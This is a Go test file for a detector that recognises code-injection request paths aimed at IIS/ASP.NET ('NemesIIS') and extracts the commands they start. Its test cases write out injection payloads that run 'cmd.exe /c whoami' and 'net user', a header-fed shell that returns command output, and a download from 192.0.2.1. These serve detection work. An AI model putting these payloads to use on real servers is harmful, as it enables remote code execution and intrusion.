package injection

import (
	"slices"
	"strings"
	"testing"
)

// The parts of a path that injects code, as a server decodes it: a curly
// quotation mark and a line separator. No path here works as a request: each
// lacks the session token and the query that make a server read it.
const (
	sep   = "\u2028"
	quote = "\u201d"
	open  = "/:" + quote + ",1)" + sep
	// guard and tail are the lines that close the method the path stands in
	// and open it again, as the write-up of the flaw gives them.
	guard = "#If P=0" + sep + "End Sub" + sep + "Shared Sub New" + sep
	tail  = sep + "End Sub" + sep + "Sub R(__ctrl)" + sep + "#Const P=1" + sep + "#EndIf" + sep + "'"
	dir   = "Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.1.2_none_0a1b/default.aspx"
	page  = "/.../.../" + dir
)

func lit(s string) string { return "\u201c" + s + quote }

// A path injects code where a quotation mark, a number and a bracket end the
// name the server writes, and a line break follows. The code is the lines
// after it, without those that hold it in place, with the commands it starts.
func TestRead(t *testing.T) {
	table, err := Load()
	if err != nil {
		t.Fatal(err)
	}
	for _, tt := range []struct {
		name, text string
		plus, ok   bool
		want       Code
	}{
		{name: "a path of a site", text: "/Content/site.css"},
		{name: "a line break alone", text: "/a" + sep + "b"},
		{name: "a constructor with no line break", text: "/a Shared Sub New() x End Sub"},
		{name: "a constructor after a line break, with no opening", text: "/a" + sep + "Shared Sub New()" + sep + "Shell(" + lit("ver") + ")" + sep + "End Sub"},
		{
			name: "the marker of the write-up: nothing is started", ok: true,
			text: open + guard + "Dim r=HttpContext.Current.Response" + sep + "r.Headers(" + lit("X-Marker") + ")=" + lit("hackedhacked") + sep + "r.End" + tail + page,
			want: Code{Form: "NemesIIS", Text: `Dim r=HttpContext.Current.Response; r.Headers("X-Marker")="hackedhacked"; r.End`, Page: dir},
		},
		{
			name: "a token before the colon, and the command line from a header", ok: true,
			text: "/HNHFea:" + quote + ",1)" + sep + guard + "Dim r=HttpContext.Current.Response" + sep +
				"Dim o=CreateObject(" + lit("WScript.Shell") + ").Exec(HttpContext.Current.Request.Headers(" + lit("X-Cmd") + "))" + sep +
				"r.Write(o.StdOut.ReadAll()):r.End" + tail + page,
			want: Code{
				Form: "NemesIIS",
				Text: `Dim r=HttpContext.Current.Response; Dim o=CreateObject("WScript.Shell").Exec(HttpContext.Current.Request.Headers("X-Cmd")); ` +
					`r.Write(o.StdOut.ReadAll()); r.End`,
				Fed: []string{"header X-Cmd"}, Takes: []string{"header X-Cmd"}, Page: dir,
			},
		},
		{
			name: "statements in the method itself, with no constructor", ok: true,
			text: "/AAAA" + quote + ",1)" + sep + "With New Net.WebClient" + sep + ".DownloadString(New UriBuilder(" + lit("http") + "," +
				lit("192.0.2.1") + ",8000," + lit("x") + ").Uri)" + sep + "End With" + sep + "'/..%20/v.aspx",
			want: Code{Form: "NemesIIS", Text: `With New Net.WebClient; .DownloadString(New UriBuilder("http","192.0.2.1",8000,"x").Uri); End With`},
		},
		{
			name: "statements between two line directives", ok: true,
			text: "/A" + quote + ",1)" + sep + "#End ExternalSource" + sep + "Response.Write(" + lit("INJECTED-") + ")" + sep +
				"Response.Write(43-1)" + sep + "#ExternalSource(\u201cBBBB/.../Default.aspx",
			want: Code{Form: "NemesIIS", Text: `Response.Write("INJECTED-"); Response.Write(43-1)`},
		},
		{
			name: "a marker joined of pieces, and a token after the comment mark", ok: true,
			text: open + guard + "Dim r=HttpContext.Current.Response" + sep + "r.Write(" + lit("NEMESIIS-RCE:") + "&" + lit("0001d0a9") +
				"&System.Environment.MachineName)" + sep + "r.End" + tail + "9e36a918" + page,
			want: Code{Form: "NemesIIS", Text: `Dim r=HttpContext.Current.Response; r.Write("NEMESIIS-RCE:"&"0001d0a9"&System.Environment.MachineName); r.End`, Page: dir},
		},
		{
			name: "a command joined of pieces and of characters by number, through a name; a slash is the backslash compiled", ok: true,
			text: open + guard + "Dim a=Chr(47)&" + lit("c whoami ") + "&ChrW(62)&" + lit(` C:/Windows/TEMP/o_k3x9qa.txt 2`) + "&Chr(&H3E)&Chr(38)&" + lit("1") + sep +
				"Diagnostics.Process.Start(" + lit("cmd.exe") + ",a)" + tail + page,
			want: Code{
				Form:     "NemesIIS",
				Text:     `Dim a=Chr(47)&"c whoami "&ChrW(62)&" C:\Windows\TEMP\o_k3x9qa.txt 2"&Chr(&H3E)&Chr(38)&"1"; Diagnostics.Process.Start("cmd.exe",a)`,
				Commands: []string{`cmd.exe /c whoami > C:\Windows\TEMP\o_k3x9qa.txt 2>&1`}, Page: dir,
			},
		},
		{
			name: "a program and its arguments, set apart", ok: true,
			text: open + guard + "Dim p As New Process()" + sep + "p.StartInfo.FileName=" + lit("cmd.exe") + sep +
				"p.StartInfo.Arguments=Chr(47)&" + lit(`c whoami`) + sep + "p.Start()" + tail + page,
			want: Code{
				Form: "NemesIIS", Text: `Dim p As New Process(); p.StartInfo.FileName="cmd.exe"; p.StartInfo.Arguments=Chr(47)&"c whoami"; p.Start()`,
				Commands: []string{`cmd.exe /c whoami`}, Page: dir,
			},
		},
		{
			name: "a space written as +, as a W3C log writes it", ok: true, plus: true,
			text: strings.ReplaceAll(open+guard+"Process.Start("+lit("cmd.exe")+",Chr(47)&"+lit("c net user")+")"+tail+page, " ", "+"),
			want: Code{Form: "NemesIIS", Text: `Process.Start("cmd.exe",Chr(47)&"c net user")`, Commands: []string{"cmd.exe /c net user"}, Page: dir},
		},
		{
			name: "percent-escapes, as a log keeps a line break", ok: true,
			text: "/:%E2%80%9D,1)%e2%80%a8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Shell(%22cmd %22%26Chr(47)%26%22c ver%22)%E2%80%A8End Sub%E2%80%A8'",
			want: Code{Form: "NemesIIS", Text: `Shell("cmd "&Chr(47)&"c ver")`, Commands: []string{"cmd /c ver"}},
		},
		{
			name: "the entities of a preservation file", ok: true,
			text: `/:&#x201d;,1)&#x2028;Shared Sub New()&#x2028;CreateObject(&quot;WScript.Shell&quot;).Run(&quot;cmd &quot;&amp;Chr(47)&amp;&quot;c ver &amp; whoami&quot;)&#x2028;End Sub`,
			want: Code{Form: "NemesIIS", Text: `CreateObject("WScript.Shell").Run("cmd "&Chr(47)&"c ver & whoami")`, Commands: []string{"cmd /c ver & whoami"}},
		},
		{
			name: "a command that ends in a field of the request", ok: true,
			text: open + guard + "Process.Start(" + lit("cmd.exe") + ",Chr(47)&" + lit("c ") + "&HttpContext.Current.Request(" + lit("c") + "))" + tail,
			want: Code{
				Form: "NemesIIS", Text: `Process.Start("cmd.exe",Chr(47)&"c "&HttpContext.Current.Request("c"))`,
				Commands: []string{"cmd.exe /c {field:c}"}, Takes: []string{"field c"},
			},
		},
		{
			name: "a command line from the user agent, and one the code works out", ok: true,
			text: open + guard + "Shell(HttpContext.Current.Request.UserAgent)" + sep +
				"Process.Start(Encoding.UTF8.GetString(Convert.FromBase64String(" + lit("d2hvYW1p") + ")))" + tail,
			want: Code{
				Form: "NemesIIS", Text: `Shell(HttpContext.Current.Request.UserAgent); Process.Start(Encoding.UTF8.GetString(Convert.FromBase64String("d2hvYW1p")))`,
				Fed: []string{"user agent", `Encoding.UTF8.GetString(Convert.FromBase64String("d2hvYW1p"))`}, Takes: []string{"user agent"},
			},
		},
		{
			name: "two programs, and a quotation mark written twice", ok: true,
			text: open + guard + "Process.Start(" + lit("whoami.exe") + ")" + sep +
				"Dim i As New ProcessStartInfo(" + lit("cmd.exe") + ",Chr(47)&" + lit(`c dir ""C:/Program Files""`) + ")" + tail,
			want: Code{
				Form: "NemesIIS", Text: `Process.Start("whoami.exe"); Dim i As New ProcessStartInfo("cmd.exe",Chr(47)&"c dir ""C:\Program Files""")`,
				Commands: []string{"whoami.exe", `cmd.exe /c dir "C:\Program Files"`},
			},
		},
		{
			name: "an object that holds the program, handed to the call that starts it", ok: true,
			text: open + guard + "Dim i As New ProcessStartInfo(" + lit("cmd.exe") + ",Chr(47)&" + lit("c ver") + ")" + sep + "Process.Start(i)" + sep +
				"Process.Start(New ProcessStartInfo(" + lit("whoami.exe") + "))" + tail,
			want: Code{
				Form: "NemesIIS", Text: `Dim i As New ProcessStartInfo("cmd.exe",Chr(47)&"c ver"); Process.Start(i); Process.Start(New ProcessStartInfo("whoami.exe"))`,
				Commands: []string{"cmd.exe /c ver", "whoami.exe"},
			},
		},
		{
			name: "a full-width mark, a number in hexadecimal and a paragraph separator", ok: true,
			text: "/:\uff02 , &H1S )\u2029Shared Sub New()\u2029Shell(\uff02ver\uff02)\u2029End Sub\u2029'",
			want: Code{Form: "NemesIIS", Text: `Shell("ver")`, Commands: []string{"ver"}},
		},
		{
			name: "a call named as a script host names it, where the code holds none", ok: true,
			text: open + guard + "job.Run(" + lit("nightly") + ")" + tail,
			want: Code{Form: "NemesIIS", Text: `job.Run("nightly")`},
		},
		{
			name: "an opening with no statement after it", ok: true,
			text: open + "#If P=0" + page,
			want: Code{Form: "NemesIIS", Page: dir},
		},
	} {
		got, ok := table.Read(tt.text, tt.plus)
		if ok != tt.ok || got.Form != tt.want.Form || got.Text != tt.want.Text || got.Page != tt.want.Page ||
			!slices.Equal(got.Commands, tt.want.Commands) || !slices.Equal(got.Fed, tt.want.Fed) || !slices.Equal(got.Takes, tt.want.Takes) {
			t.Errorf("%s: Read(%q) =\n %+v, %v; want\n %+v, %v", tt.name, tt.text, got, ok, tt.want, tt.ok)
		}
		if tt.ok && !table.Carries(tt.text) {
			t.Errorf("%s: Carries(%q) is false of a text that injects code", tt.name, tt.text)
		}
	}
}

// A text that quotes a request as a W3C log writes it is read with each "+"
// as a space; one that holds a space is read as it stands.
func TestReadQuoted(t *testing.T) {
	table, err := Load()
	if err != nil {
		t.Fatal(err)
	}
	code := open + guard + "Process.Start(" + lit("cmd.exe") + ",Chr(47)&" + lit("c net user") + ")" + tail + page
	for _, tt := range []struct {
		name, text, want string
		plus             bool
	}{
		{"a + for each space", strings.ReplaceAll(code, " ", "+"), "cmd.exe /c net user", true},
		{"spaces, and a + that joins", strings.ReplaceAll(code, lit("c net user"), lit("c net ")+"+"+lit("user")), "cmd.exe /c net user", false},
	} {
		got, plus, ok := table.ReadQuoted(tt.text)
		if !ok || plus != tt.plus || !slices.Equal(got.Commands, []string{tt.want}) {
			t.Errorf("%s: ReadQuoted = %q, %v, %v; want %q, %v", tt.name, got.Commands, plus, ok, tt.want, tt.plus)
		}
	}
	if _, plus, ok := table.ReadQuoted("/a+b"); ok || plus {
		t.Error("a text that injects nothing is read")
	}
}

// What one text gives is bounded, and a table with nothing in it reads nothing.
func TestReadIsBounded(t *testing.T) {
	table, err := Load()
	if err != nil {
		t.Fatal(err)
	}
	var many strings.Builder
	for range maxCommands + 8 {
		many.WriteString("Shell(" + lit("ver") + ")" + sep)
	}
	got, ok := table.Read(open+guard+many.String()+"End Sub", false)
	if !ok || len(got.Commands) != maxCommands {
		t.Errorf("code that starts %d commands gives %d, want %d", maxCommands+8, len(got.Commands), maxCommands)
	}
	long := open + guard + "Shell(" + lit(strings.Repeat("a", 2*maxCode)) + ")" + sep + "End Sub"
	if got, ok = table.Read(long, false); !ok || len(got.Text) != maxCode || len(got.Commands) != 1 || len(got.Commands[0]) != maxCommand {
		t.Errorf("long code is kept as %d bytes with a command of %d, want %d and %d", len(got.Text), len(got.Commands[0]), maxCode, maxCommand)
	}
	if _, ok = table.Read(strings.Repeat("a", MaxText)+long, false); ok {
		t.Error("code past the first MaxText bytes of a text is read")
	}
	lines := open + guard + strings.Repeat("x()"+sep, 5000) + strings.Repeat(sep, 5000) + "Shell(" + lit("ver") + ")" + sep + "End Sub"
	if got, ok = table.Read(lines, false); !ok || !slices.Equal(got.Commands, []string{"ver"}) {
		t.Errorf("a statement behind 10,000 others is hidden by them: %q", got.Commands)
	}
	// Two codes that differ behind what is kept of them are two.
	other := open + guard + "Shell(" + lit(strings.Repeat("a", 2*maxCode)+"b") + ")" + sep + "End Sub"
	one, _ := table.Read(long, false)
	two, _ := table.Read(other, false)
	if one.Text == two.Text || len(two.Text) != maxCode {
		t.Errorf("two long codes are kept as one: %q", two.Text[maxCode-120:])
	}
	// A name that is given itself, and brackets inside brackets, end.
	loop := open + guard + "Dim a=" + lit("x") + sep + strings.Repeat("a=a&a"+sep, 40) + "Shell(" + strings.Repeat("(", 4*maxDepth) + "a" +
		strings.Repeat(")", 4*maxDepth) + ")" + sep + "End Sub"
	if got, ok = table.Read(loop, false); !ok || len(got.Commands)+len(got.Fed) != 1 {
		t.Errorf("a name given itself gives %q and %q", got.Commands, got.Fed)
	}
	// Names that each hold the one before many times over do not grow without end.
	var grown strings.Builder
	grown.WriteString("Dim n0=" + lit(strings.Repeat("x", 64)) + sep)
	for i := 1; i <= 3; i++ {
		grown.WriteString("Dim n" + string(rune('0'+i)) + "=" + strings.TrimSuffix(strings.Repeat("n"+string(rune('0'+i-1))+"&", 200), "&") + sep)
	}
	if got, ok = table.Read(open+guard+grown.String()+"Shell(n3)"+sep+"End Sub", false); !ok || len(got.Commands) != 1 || len(got.Commands[0]) != maxCommand {
		t.Errorf("names that hold each other give %d commands, the first of %d bytes", len(got.Commands), len(strings.Join(got.Commands, "")))
	}
	fed := open + guard + "Shell(" + strings.Repeat("f", 4*maxWritten) + "())" + sep + "End Sub"
	if got, ok = table.Read(fed, false); !ok || len(got.Fed) != 1 || len(got.Fed[0]) != maxWritten {
		t.Errorf("a long expression is kept as %q", got.Fed)
	}
	if _, ok = (Table{}).Read(long, false); ok || (Table{}).Carries(long) || (Table{}).Marks() != nil {
		t.Error("a table with nothing in it reads code")
	}
	if got := table.Marks(); !slices.Equal(got, []string{")" + sep, ")\u2029"}) {
		t.Errorf("Marks() = %q", got)
	}
}

func TestDecodeRejects(t *testing.T) {
	const (
		breaks = `"breaks": {"to": "; ", "from": ["\u2028"]}`
		form   = `{"name": "A", "opens": "/:", "closes": "^'", "page": "(?P<page>p)", "marks": [")\u2028"]}`
		rest   = `"scaffold": ["^End"], "assigns": "(?P<name>n)(?P<adds>&)?=(?P<value>v)", "character": "(?P<code>c)", ` +
			`"starts": [{"call": "x\\(", "program": 1}], "takes": [{"from": "header", "pattern": "h(?P<name>n)"}]`
		ok = `{` + breaks + `, "readable": [], "forms": [` + form + `], ` + rest + `}`
	)
	if _, err := decode([]byte(ok)); err != nil {
		t.Fatalf("a table with one form: %v", err)
	}
	with := func(old, to string) string {
		if !strings.Contains(ok, old) {
			t.Fatalf("the table holds no %q", old)
		}
		return strings.Replace(ok, old, to, 1)
	}
	for name, tt := range map[string][2]string{
		"not json":                {`{`, "injections.json"},
		"an unknown key":          {with(`"readable"`, `"more": 1, "readable"`), "unknown field"},
		"trailing data":           {ok + `{}`, "trailing data"},
		"no line break":           {with(`["\u2028"]`, `[]`), "breaks"},
		"a rewrite to nothing":    {with(`"readable": []`, `"readable": [{"to": "", "from": ["a"]}]`), "readable[0]"},
		"a way given twice":       {with(`"readable": []`, `"readable": [{"to": "b", "from": ["a", "a"]}]`), "given twice"},
		"no forms":                {with(form, ``), "no forms"},
		"an empty name":           {with(`"name": "A"`, `"name": ""`), "empty or used twice"},
		"a name used twice":       {with(form, form+`,`+form), "empty or used twice"},
		"an opening with group":   {with(`"opens": "/:"`, `"opens": "(/:)"`), "opens needs"},
		"no closing":              {with(`"closes": "^'"`, `"closes": ""`), "closes needs"},
		"a page with two":         {with(`(?P<page>p)`, `(?P<page>p)(q)`), "page needs"},
		"no marks":                {with(`[")\u2028"]`, `[]`), "no marks"},
		"a mark of one":           {with(`[")\u2028"]`, `[")"]`), "fewer than two"},
		"no scaffold":             {with(`["^End"]`, `[]`), "no scaffold"},
		"a bad scaffold":          {with(`["^End"]`, `["("]`), "scaffold[0]"},
		"an assignment unnamed":   {with(`(?P<name>n)`, `n`), "assigns"},
		"a character unnumbered":  {with(`(?P<code>c)`, `c`), "character"},
		"no starts":               {with(`[{"call": "x\\(", "program": 1}]`, `[]`), "no starts"},
		"a start with no place":   {with(`"program": 1}`, `"program": 0}`), "starts[0]"},
		"a start of two kinds":    {with(`{"call": "x\\(",`, `{"call": "x\\(", "set": "y=",`), "starts[0]"},
		"a start of neither kind": {with(`{"call": "x\\(",`, `{`), "starts[0]"},
		"one place for both":      {with(`"program": 1}`, `"program": 1, "arguments": 1}`), "starts[0]"},
		"a set of two places":     {with(`{"call": "x\\(", "program": 1}`, `{"set": "y=", "program": 1, "arguments": 2}`), "starts[0]"},
		"a bad start":             {with(`"x\\("`, `"("`), "starts[0]"},
		"a bad condition":         {with(`{"call": "x\\(",`, `{"call": "x\\(", "with": "(",`), "starts[0]"},
		"no takes":                {with(`[{"from": "header", "pattern": "h(?P<name>n)"}]`, `[]`), "no takes"},
		"a take from nowhere":     {with(`"from": "header"`, `"from": ""`), "takes[0]"},
		"a take with a group":     {with(`h(?P<name>n)`, `h(?P<other>n)`), "takes[0]"},
	} {
		if _, err := decode([]byte(tt[0])); err == nil || !strings.Contains(err.Error(), tt[1]) {
			t.Errorf("%s: error = %v, want one containing %q", name, err, tt[1])
		}
	}
}
